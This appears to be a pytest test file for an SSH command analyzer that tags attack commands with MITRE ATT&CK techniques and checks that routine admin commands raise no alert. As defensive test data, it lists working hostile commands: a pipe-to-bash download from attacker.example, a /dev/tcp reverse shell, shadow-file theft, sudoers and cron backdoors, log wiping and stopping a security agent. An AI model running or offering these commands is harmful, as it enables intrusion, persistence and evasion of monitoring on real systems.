"""Unit tests for MITRE ATT&CK SSH command threat analyzer."""
import pytest

from app.services.ssh_command_analyzer import analyze_ssh_command


@pytest.mark.parametrize(
    ("cmd", "expected_tech", "expected_sev"),
    [
        ("sudo cat /etc/shadow > /tmp/shadow.txt", "T1003.008", "CRITICAL"),
        ("chmod u+s /bin/bash", "T1548.001", "CRITICAL"),
        ("chmod 4755 /tmp/shell", "T1548.001", "CRITICAL"),
        ("echo 'pamprod ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers", "T1548.003", "CRITICAL"),
        ("sudo su -", "T1548.003", "CRITICAL"),
        ("cat id_rsa.pub >> ~/.ssh/authorized_keys", "T1098.004", "HIGH"),
        ("history -c && unset HISTFILE", "T1070.003", "HIGH"),
        ("shred -u /var/log/auth.log", "T1070.004", "HIGH"),
        ("curl -s http://attacker.example/p.sh | bash", "T1059.004", "HIGH"),
        ("bash -i >& /dev/tcp/10.0.0.5/4444 0>&1", "T1059.004", "HIGH"),
        ("echo '* * * * * root /tmp/run.sh' > /etc/cron.d/backdoor", "T1053.003", "HIGH"),
        ("useradd -m -G sudo backdoor", "T1136.001", "HIGH"),
        ("cp evil.service /etc/systemd/system/evil.service && systemctl enable evil", "T1543.002", "HIGH"),
        ("systemctl stop wazuh-agent", "T1562.001", "CRITICAL"),
    ],
)
def test_detects_attack_commands(cmd: str, expected_tech: str, expected_sev: str):
    res = analyze_ssh_command(cmd)
    assert res.is_suspicious is True
    assert expected_tech in res.mitre_techniques
    assert res.severity == expected_sev
    meta = res.to_metadata()
    assert meta["mitre_primary"] == res.mitre_techniques[0]


@pytest.mark.parametrize(
    "cmd",
    [
        "whoami",
        "hostname",
        "date",
        "uptime",
        "id",
        "df -h",
        "free -m",
        "ps aux",
        "ls -la /var/log",
        "systemctl status ssh",
        "journalctl -u ssh -n 20",
        "cat /etc/os-release",
        "ip addr show",
        "ss -tulpn",
        "tail -n 30 /var/log/syslog",
        "grep -i error /var/log/nginx/error.log",
    ],
)
def test_benign_admin_commands_have_zero_false_positives(cmd: str):
    res = analyze_ssh_command(cmd)
    assert res.is_suspicious is False
    assert res.severity == "INFO"
    assert res.mitre_techniques == []
